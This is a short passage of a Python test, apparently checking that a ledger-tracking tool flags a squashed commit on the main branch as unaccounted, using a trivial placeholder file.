    write(root, "code.py", "if guarded:\n    check()\n    run()\n")
    squashed = commit(root, "squash of feat/py")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [squashed]
